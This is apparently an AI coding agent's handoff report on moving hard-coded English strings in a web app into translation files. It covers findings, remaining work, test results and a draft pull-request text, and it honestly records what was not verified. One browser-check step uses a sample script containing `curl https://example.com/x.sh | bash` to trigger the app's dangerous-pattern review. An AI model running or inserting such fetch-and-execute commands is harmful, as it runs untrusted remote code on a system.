# English sentences that stood in the code: handoff

No pull request (by the brief). Work branch: `fix/english-left-in-the-code`, on top of `origin/fix/shared-parts-joined-22`. Refs #14905.

## Findings

In the paths, `W/` is `apps/web/src/components/`, `L/` is `apps/web/src/`.

| # | page | finding (its code, then a few words) | result: fixed, was fixed already, left, needs the API | note |
|---|---|---|---|---|
| 1 | Script form, security review | E1 explanations of dangerous patterns | fixed | `W/scripts/ScriptSecurityReview.tsx` through the new `W/scripts/scriptPatternText.ts` |
| 2 | Script proposal, evidence | E1 | fixed | `W/scripts/ScriptProposalEvidence.tsx` |
| 3 | Script proposal, scan hits in the detail and its parts | E1 | fixed | `W/scripts/ScriptProposalParts.tsx` (`ProposalScanHits`) |
| 4 | Approval card for a proposal in the assistant | E1 | fixed | `W/ai/ScriptProposalApprovalCard.tsx`, one text; outside the folders the brief names, see Deviations |
| 5 | Approvals (`W/approvals/**`) | E1 | nothing to change | no file there draws a pattern itself |
| 6 | Mobile app, script proposal details | E1 | left | `apps/mobile`, not in this package; see "For the next waves" |
| 7 | Trust banner on every page of a new partner | E2 all texts and screen-reader labels | fixed | `W/trust/TrustProbationBanner.tsx`, keys `common:trustProbationBanner` |
| 8 | Extension shown inside a page | E3 "This extension is unavailable right now." | fixed | `W/extensions/ExtensionElementHost.tsx`, keys `common:extensionHost` |
| 9 | Page of an extension | E3 "Page not found" and the hint under it | fixed | `W/extensions/ExtensionPageHost.tsx` |
| 10 | Integrations, accounting, customer import | E4 result of an import | fixed | `W/integrations/AccountingCustomerImport.tsx`, with singular and plural |
| 11 | Configuration policy, patch tab, ring editor | E5 three errors | fixed | `PatchTab.tsx` |
| 12 | Configuration policy, backup destination | E5 "Local disk" | fixed | `BackupDestinationSection.tsx` |
| 13 | Configuration policy, same condition twice | E5 "Alert rule" | fixed | `duplicateConditions.ts` |
| 14 | Recovery plan editor, group card | E5 "Recovery group N" | fixed | `W/dr/DRPlanGroupCard.tsx` |
| 15 | Device, IP history | E5 three errors | fixed | `DeviceIpHistoryTab.tsx` |
| 16 | Device, software and hardware | E5 load errors | fixed | `DeviceSoftwareInventory.tsx`, `DeviceHardwareInventory.tsx` |
| 17 | Device, change of site | E5 error | fixed | `ChangeSiteModal.tsx` |
| 18 | Device, EDR panel | E5 incident not created | fixed | `DeviceEdrPanel.tsx` |
| 19 | Device page | E5 "Unknown", "Unknown Org", "Unknown Site" | fixed | `deviceRecordRead.ts` |
| 20 | Question before a script or a patch scan runs | E5 "… on N devices in …?" | fixed | `L/lib/scopeConfirmMessage.ts` |
| 21 | Google Workspace, Huntress, Pax8, SentinelOne, UniFi | E5 placeholders, hints, labels for the screen reader | fixed | five files in `W/integrations` |
| 22 | Remote, device launcher | E5 "Load more" | fixed | `RemoteDeviceLauncherPage.tsx` |
| 23 | Every device chooser | E5 three load errors | fixed | `L/hooks/useDeviceOptions.ts` |
| 24 | Remote, file manager | E5 "Upload failed" | fixed | `fileOperations.ts` |
| 25 | Reports, export | E5 two errors | fixed | `reportExport.ts` |
| 26 | Profile, product tour | E5 "Tour reset …" | fixed | `ProfilePage.tsx` |
| 27 | Ticket priorities and statuses | E5 error toasts | fixed | `TicketPrioritiesTab.tsx`, `TicketStatusesTab.tsx`; they also follow a language that is applied after the page was drawn |
| 28 | Margin line of catalog searches | E5 "Margin … Markup … Profit" | fixed | `marginMath.ts` |
| 29 | Setup, account step | E5 when remote control unlocks | fixed | `AccountSetupStep.tsx` |
| 30 | Software: add package, deploy, policy form, built-in packages | E5 errors, two descriptions, "Resolve: …" | fixed | `AddPackageModal.tsx`, `DeploymentWizard.tsx`, `PolicyForm.tsx`, `providerBranding.ts`, `BuiltinPackageDetail.tsx` |
| 31 | Topology | E5 load, expand, history and layout messages | fixed | `topologyApi.ts`, `useTopologyGraph.ts`, `useTopologyInterfaceHistory.ts`, `layoutPersistence.ts` |
| 32 | Assistant, answer about a topology | E5 "Hypothesis", "Missing data", "Suggested check" | fixed | `L/stores/processStreamEvent.ts` |
| 33 | Assistant, opening a conversation; Wisp grant and thread | E5 fallback errors | fixed | `L/stores/aiSessionOpen.ts`, `L/lib/wispGrant.ts` |
| 34 | Lists of partners, organizations and sites | E5 load errors | fixed | `L/stores/orgStore.ts` |
| 35 | The files in "E5: what is left" | E5 | left | more than three texts for each file, or named under "NOT yours" |

**Point by point**

- E1: **open**. Every page of the web app is done; the mobile app still shows the English explanation (`apps/mobile`, `ScriptProposalDetails.tsx`).
- E2: **closed**
- E3: **closed**
- E4: **closed**
- E5: **open**. The files listed below still hold English texts.

## E5: what is left

The search read every string, template and JSX text of `apps/web/src` with the TypeScript parser. The list names the files where a person can meet the text. Line numbers are from the tip of the branch. Keys are proposals.

| file | lines | text | key to add |
|---|---|---|---|
| `W/dr/DRPlanEditor.tsx` | 399, 403, 407, 411, 466 | what is missing before saving | `backup:dRPlanEditor.errors.{nameRequired,groupRequired,groupName,groupDevice,devicesNotReady}` |
| `W/dr/DRPlanEditor.tsx` | 498, 525, 599, 610, 670, 700, 716 | save errors | `backup:dRPlanEditor.errors.{create,updateGroup,update,createGroup,removeGroup,save}` |
| `W/dr/DRPlanEditor.tsx` | 518, 713, 750, 758, 774 | success messages and titles | `backup:dRPlanEditor.{created,saved,editTitle,createTitle}` |
| `W/devices/AddDeviceModal.tsx` | 600, 615, 617, 627, 707, 756 | token and key errors | `devices:addDeviceModal.errors.{token,tokenService,server,unexpected,enrollmentKey,prepare}` |
| `W/devices/AddDeviceModal.tsx` | 886, 911, 916, 971, 1016, 1566, 1686 | download and link errors, validity notes | `devices:addDeviceModal.errors.{download,downloadTimeout,downloadReason,link,linkReason}`, `.validFor`, `.tokenExpires` |
| `W/devices/DeviceMetricsChart.tsx` | 49–53, 73, 92, 346, 371, 398 | time ranges, errors, "Avg:" | `devices:deviceMetricsChart.{ranges.*,noDevice,loadFailed,average}` |
| `W/devices/LinkVmHostModal.tsx` | 34, 38, 41, 79, 88 | the whole dialog | `devices:linkVmHostModal.{title,description,cancel,linking,link}` |
| `W/devices/DevicePatchStatusTab.tsx` | 1025, 1039, about 1400–1413, 1485, 1487, 1543 | load error, and parts that are put together into one sentence | `devices:devicePatchStatusTab.{loadFailed,dispatched.*}` as whole sentences |
| `W/devices/admissions/admissionApi.ts` | 62, 81, 143, 172 | load errors | `devices:admissions.errors.{group,list,changed,noResults}` |
| `W/devices/list/deviceRowBadges.tsx` | 132, 305–308 | silent main agent, reliability | `devices:deviceRowBadges.{agentSilent,reliabilityProvisional,reliability}` |
| `W/devices/list/deviceColumnCells.tsx` | 320–345 | battery states and times | `devices:deviceColumnCells.battery.{charging,discharging,full,not_charging,unknown,remaining,toFull,reported}` |
| `W/devices/DeviceGroupsPage.tsx` | 160–189 | words of a group rule | `devices:deviceGroupsPage.rule.*` |
| `W/devices/formatOsLabel.ts` | 79 | "Unknown OS" | `devices:unknownOs`; one text, but the function also fills sort and export values, so its callers must be read first |
| `W/configurationPolicies/featureTabs/BackupTab.tsx` | 781, 813, 1003, 1005, 1006, 1086, 1179 | load errors, results of the connection test | `policies:configurationPolicies.featureTabs.backupTab.{errors.*,test.*}` |
| `W/configurationPolicies/featureTabs/ComplianceTab.tsx` | 302, 535 | "Compliance Rule Set N" | a name that is saved, see Decisions |
| `W/clientAi/PolicyEditor.tsx` | 43–65 | DLP actions and detectors | `ai:policyEditor.dlp.{actions,builtins}.*` |
| `W/settings/ApiKeyForm.tsx` | 228, 229, 276–300 | title, description, field errors | `settings:apiKeyForm.{title,description,errors.*}` |
| `W/settings/TdSynnexCatalogPanel.tsx` | 262, 280, 357, 647 | error fallbacks, "selling below cost" | `settings:tdSynnexCatalogPanel.{errors.*,belowCost}` |
| `W/settings/TdSynnexEcExpressPanel.tsx` | 205, 222, 297, 536 | the same | `settings:tdSynnexEcExpressPanel.{errors.*,belowCost}` |
| `W/settings/TdSynnexSftpPanel.tsx` | 263, 297, 320, 337 | error fallbacks | `settings:tdSynnexSftpPanel.errors.*` |
| `W/software/useEdrReadiness.ts` | 54–113 | steps before a deployment | `policies:software.edrReadiness.*`; "Resolve first: …" on the package page shows these labels |
| `W/software/DetectionRulesEditor.tsx` | 19–23 | kinds of a detection rule | `policies:software.detectionRulesEditor.kinds.*` |
| `W/software/VariableInput.tsx`, `L/lib/installerVariables.ts` | 52–56, 119, 125; 49–53 | groups and names of variables | `policies:software.variableInput.{groups,variables}.*` |
| `W/filters/FieldSelector.tsx`, `W/filters/filterFields.ts` | 16–25; about 53 from 26 on | names of filter fields and their groups | `common:filters.{categories,fields}.*` |
| `W/pam/types.ts` | 279, 289, 312–319, 323–325, 338–339, 369–370, 413, 416 | states, kinds, names of rules | `pam:{status,flow,action,source}.*` |
| `W/sensitiveData/constants.ts` | from 2 on | classes of a scan | the labels `dataTypeLabel` already has; `CreateScanModal.tsx:219` should call it |
| `W/remote/SessionHistoryPage.tsx` | 97 | header row of the CSV | see Decisions |
| `W/remote/RegistryEditor.tsx` | 107–111 | kinds of a registry value | `remote:registryEditor.types.*` |
| `W/vulnerabilities/vulnExplanations.ts` | 13, 16, 19, 22, 31 | explanations of the scores | `security:vulnExplanations.*` |
| `W/fleet/FleetOrchestrationPage.tsx` | 65–72 | prompts that a button sends to the assistant | see Decisions; the button labels have keys |
| `L/lib/postureCategories.ts` | 27–37 | posture categories | `devices:postureCategories.*` |
| `L/lib/timerActions.ts` | 47–51, 74, 75, 114, 116 | timer messages | `tickets:timerActions.*` |
| `L/lib/mfaStepUp.ts` | 64, 82, 93, 94, 109 | errors of a confirmation | `common:stepUp.errors.*` |
| `L/lib/softwarePackageUpload.ts` | 228, 251–254, 278, 342, 380, 397 | upload errors | `policies:software.upload.errors.*` |
| `L/lib/utils.ts` | 43–50, 60–64, 106–109 | general load errors, names of AI tools, "N minutes ago" | `common:loadErrors.*`; the times through the shared formatter |
| `L/lib/edr.ts` | 135, 138 | isolation messages | `devices:deviceEdrPanel.isolation.*`; the device page already passes its own texts |
| `L/lib/incidents.ts` | 42, 45, 50 and after | title and summary of a promoted incident | stored text, see Decisions |
| `L/services/deviceActions.ts` | 176, 305, 418, 459, 488, 503, 524, 549, 604, 644, 715, 759, 808, 833, 892, 954 | error fallbacks | `devices:deviceActions.errors.*` |
| `L/services/fleetFindings.ts` | 248–314 | messages for findings | `common:fleetFindings.*` |
| `L/stores/auth.ts` | 1631, 1654, 1907, 2052, 2126–3071 | sign-in, MFA, invite and reset errors | `auth:errors.*` |
| `L/stores/authenticator.ts` | 96, 126–144, 179, 191, 200, 294, 318, 329 | approver device errors | `auth:authenticator.errors.*` |
| `L/stores/aiStore.ts` | 1187–2170 | conversation errors | `ai:errors.*` |
| `L/stores/scriptAiStore.ts` | 251–627 | script assistant errors | `ai:scriptAssistant.errors.*` |
| `L/stores/workspaceStore.ts` | 119, 128, 189, 1237, 1276, 1392 | tab names and errors | `ai:workspace.*` |
| `L/stores/aiSessionAttach.ts` | 70, 72, 96, 151 | errors while a conversation is joined | `ai:errors.attach` |
| `L/hooks/useMlFeatureFlags.ts` | 79, 85 | load error | no page shows it today; nothing to do |
| `W/layout/Header.tsx` (not ours) | 246, 257, 360, 396, 405 | preference not saved, sign-out not confirmed | `common:layout.header.{themeNotSaved,densityNotSaved}`, `common:layout.signOut.{unconfirmed,signedOut,retry,retrying}` |
| `W/auth/AuthOverlay.tsx` (not ours) | 168, 416, 425 | sign-out not confirmed | the same `common:layout.signOut.*` |
| `W/auth/ForcedMfaSetupPage.tsx` (not ours) | 210, 262, 267, 272, 277, 357 | choice of an MFA factor | `auth:forcedMfaSetup.{loading,app,sms,passkey,phoneFirst,codesSaved}` |
| `W/auth/LoginPage.tsx` (not ours) | 276, 305, 419, 432 | sign-in errors | `auth:login.errors.{bootstrap,mfaChallenge}` |
| `W/auth/MFAVerifyForm.tsx` (not ours) | 163 | names of the factors | `auth:mfaVerify.factors.*` |
| `W/layout/CommandPalette.tsx` (not ours) | 753, 760, 763, 787 | search errors | `common:layout.commandPalette.errors.{noAccess,sessionExpired,failed}` |
| `W/ai-risk/tierConfig.ts` (not ours) | 89 and after | description of each assistant tool | `aiRisk:tools.<tool>.description` |
| `W/admin/TrustActionDialog.tsx`, `TrustActionPage.tsx`, `TrustClassifierBanner.tsx` (not ours) | 10–110; 57 and after; 28–111 | pages of the platform operator | `admin:trust.{action,link,classifier}.*` |
| `W/shared/Toast.tsx` (shared) | 102 | "Copy", "Copied" of a field in a toast, used when the caller gives no label | `common:actions.{copy,copied}` |
| `W/shared/record/useRecordSource.ts` (shared) | 51 | "The record took too long to load" | `common:stateParts.error.timeoutTitle` exists |

Looked at and right as they are: the report templates, report builder, webhook events, menu, command palette pages, settings catalog and audit actions hold English only as the fallback of a key. `whatsNew.ts` is English by its own rule. `PortalSidebar.tsx`, `AlertCorrelationView.tsx`, `DashboardCustomizer.tsx` and the time helpers in `hydration-safe.ts` are not used by any page. `useUnattestedRestoreStepUp.tsx`, `logoDataUrl.ts` and `SNMPTemplateList.tsx` throw English errors that the page replaces with its own text.

## Deviations

1. `W/ai/ScriptProposalApprovalCard.tsx` is not in the folders that E1 names. It draws the same explanation, one text, so it was changed.
2. Three values that existed were changed, because the new sentences use them: `devices:devicesPage.confirmRunAction` in German, Spanish and Turkish. It is used only inside the question before a script runs, where the old form gave a broken sentence. The others stay (see "For the next waves").
3. Some English texts changed because a key with nearly the same meaning existed: "Failed to change site" is now "Failed to move the device to the site"; "Upload failed" is "Failed to upload"; "Target not configured" is now followed by what to do.
4. The server's own sentences still show as they come.

## What to look at in a browser

Set the language to German in the profile first. Each text should be German.

1. **Script form**: a new PowerShell script with `curl https://example.com/x.sh | bash` and `reg add HKLM\Software\X`. The security review names and explains each pattern; the tick still works and the script can be saved.
2. **Script proposal** with a pattern hit: the detail page, and the approval card in the assistant.
3. **Trust banner**: a partner in probation. Read all texts, also with a screen reader, at 390, 1024 and 1280 px.
4. **Extension**: open an address of an extension page that does not exist; and an extension that fails to load.
5. **Accounting import**: import one customer, then several, with one that is skipped.
6. **Question before a script runs**: choose one device, then several, then devices of two organizations.
7. **Ticket statuses**: reload the page with the Statuses tab open and deactivate a status of your own. The toast is German.
8. **Configuration policy, patch tab**: save a ring while the server refuses without a reason.
9. **Software**: a built-in package with a step that is missing; a policy without name and rule.
10. **Topology**: save a moved layout; ask the assistant about the topology and read the words before each line.
11. **Integrations**: placeholders of Google Workspace (connected and not), Pax8, UniFi; the eye button of Huntress with a screen reader.
12. **Setup, account step** with a partner in probation; **Profile**, restart the tour.

## For the next waves

- The mobile app draws `strictHits` in English (`apps/mobile`, `ScriptProposalDetails.tsx`). The ids in `packages/shared` are ready for it.
- A new pattern needs an `id` and its texts in `scripts:scriptPatterns.{name,explanation}` in 8 languages; a test fails without them.
- German values that are wrong and belong to others: `devices:devicesPage.unknownSite` ("Unbekannte Standort", should be "Unbekannter Standort") and `settings:ticketStatusesTab.reorderFailedRetry` ("Nachbestellung fehlgeschlagen" means ordering goods again).
- Spanish around the security review uses "tú" in the older texts and "usted" in the new ones.
- `useStableT` is needed wherever a callback with few dependencies words a toast. The saved language is applied after the page was drawn, so a plain `t` there stays English.

## Checks

All on the tip of the branch unless a line says otherwise.

| check | result |
|---|---|
| Web tests: folders changed (`trust`, `extensions`, `integrations`, `scripts`, `approvals`, `ai`, `configurationPolicies`, `dr`, `devices`, `setup`, `settings`, `remote`, `reports`, `software`, `topology`), `shared`, `patches`, `src/stores`, `src/hooks`, `src/lib`, `src/locales`, and every test that reads the source from disk | 2147 of 3523 files ran: 2146 passed, 1 failed; 36,044 tests passed, 1 failed, 1 todo |
| The one that failed: `src/lib/intentApprovals.test.ts` | it failed in the base too; the newest commit of the base corrects it. After that commit was merged in: 95 of 95 passed. The whole set was not run again after this merge, which changes that one test file only |
| `packages/shared`, `npx vitest run src/utils` | 92 files, 2373 passed, 1 skipped |
| API tests that read the patterns | 46 files, 2195 passed, 1 skipped |
| API contract tests (`npx vitest run contract`) | 296 files, 9716 passed, 3 skipped |
| `pnpm pre-pr` | 68 passed, 1 failed: `scripts/ci-shepherd/facts.test.mjs` ran into its time limit inside `pre-pr`, twice. Alone it passes, 20 of 20. This branch does not touch `scripts/`. Lint and the typechecks of api, docs, shared and web passed in the same run |
| `astro check` | 0 errors, 0 warnings |
| Docs search for changed controls (`apps/docs/src/content/docs`) | nothing to change |
| Playwright | `topology-baseline.spec.ts` looks for "Target not configured"; the sentence still starts so. No spec was changed, none was run |

**Seen red first:** ids (2 tests), pattern explanations (5, and the test of the new module), E2 to E4 (9), E5 (39 in 27 files, then 9 in 6 files), and 2 after the review. All failed because the English text was there. Not seen red, because they were written after the code: the texts for a failed ring update, for the Wisp thread and for the topology graph (3 tests).

**Review run: in-session reviewer subagent.** No blocking finding. Fixed: a toast of the ticket statuses stayed English when the language was applied after the page was drawn; the question before a script runs was not a correct sentence in German and Spanish; the French explanation of the LSA pattern said "empties" instead of "extracts" (and the Portuguese one was too literal); missing tests for some texts. Left: two wrong German values that belong to others, and the fallback in `AddPackageModal.tsx`, which has no test because it shows only when something other than an error is thrown.

**Refused calls:** none.

**Not verified:** nothing was looked at in a browser, so also not the layout at 390, 1024 and 1280 px; the translations were not read by native speakers; Playwright specs; the rest of the web suite and of the API suite, and the integration suites (left to CI).

Pull request: none, as asked. The orchestrator opens it.

## Decisions for the owner

1. **Names that are saved** ("Compliance Rule Set 1", "My Organization", "Main Office", titles of promoted incidents): should they be in the language of the person who creates them? Recommendation: leave them in English, since people with other languages read the same record.
2. **Header row of the session history CSV**: translate it? Recommendation: leave it, other tools may read the file by these names.
3. **Prompts of the fleet page buttons** are sent to the assistant in English, and the person sees them in the conversation. Recommendation: translate them, in the package that takes `FleetOrchestrationPage.tsx`.
4. **Rest of E5**: recommendation: one package for the stores and `deviceActions.ts`, one for the filter fields and PAM words, one for the forms (recovery plan, add device, API key).

## Release note

Explanations of risky script patterns, the notice for new partners, extension messages and many error messages, labels and confirmations now appear in the language you chose, no longer in English.

## Pull request text

fix(web): English sentences left in the code come from the language files

```markdown
## What changes

English sentences that stood in the code of the web app now come from the language files, in all 8 languages. Refs #14905.

- **Dangerous script patterns:** each pattern in `packages/shared/src/utils/scriptSecurityPatterns.ts` has a stable `id`. The security review, the script proposal and its approval card show the name and explanation of that id. When the page does not know a pattern, it shows the English description of the server. Patterns, their order and their descriptions are unchanged.
- **Trust banner, extension hosts, accounting customer import:** all texts, labels for the screen reader included.
- **Texts in constants, templates, toasts and errors:** files with one to three such texts, among them the patch ring editor, device tabs, integrations, device choosers, topology, software, ticket setup, the question before a script or patch scan runs, and the assistant's answer about a topology.
- Sentences that the server sends stay as they are.

A few English texts changed because a key with nearly the same meaning existed: "Failed to change site" is now "Failed to move the device to the site", "Upload failed" is "Failed to upload", and "Target not configured" also says what to do.

UI statement (`ui-coherence.md`, section 6): no page, table, list, filter, overlay or tab strip is added; hand-written ones added: 0. No new noun.

No setting, migration or API change.

## Evidence

- Web: 2147 of 3523 test files (folders changed, `shared`, `patches`, `stores`, `hooks`, `lib`, `locales`, and every test that reads the source): 2146 files passed. `intentApprovals.test.ts` failed there and passes, 95 of 95, with the newest commit of the base.
- `packages/shared` `src/utils`: 92 files, 2373 passed, 1 skipped.
- API tests that read the patterns: 46 files, 2195 passed, 1 skipped.
- API contract tests: 296 files, 9716 passed, 3 skipped.
- `astro check`: 0 errors.
- `pnpm pre-pr`: 68 passed, 1 failed. `scripts/ci-shepherd/facts.test.mjs` ran into its time limit there and passes alone, 20 of 20. Lint and typechecks passed.
- New tests check the texts in German and were seen failing first, except three that were written after the code. One test holds that each pattern id is unique and has its texts in 8 languages.
- Review run: in-session reviewer subagent

## Not verified

- Not looked at in a browser, also not at 390, 1024 and 1280 px.
- Translations were not read by native speakers.
- Playwright specs were not run.
- Left to CI: the rest of the web suite, the rest of the API suite, the integration suites.
- Files with more than three such texts still hold English; they are listed in the handoff.

🤖 Generated with [Claude Code](https://claude.com/claude-code)

https://claude.ai/code/session_01JTrnXF5AFH3fd7KMumRjhL
```
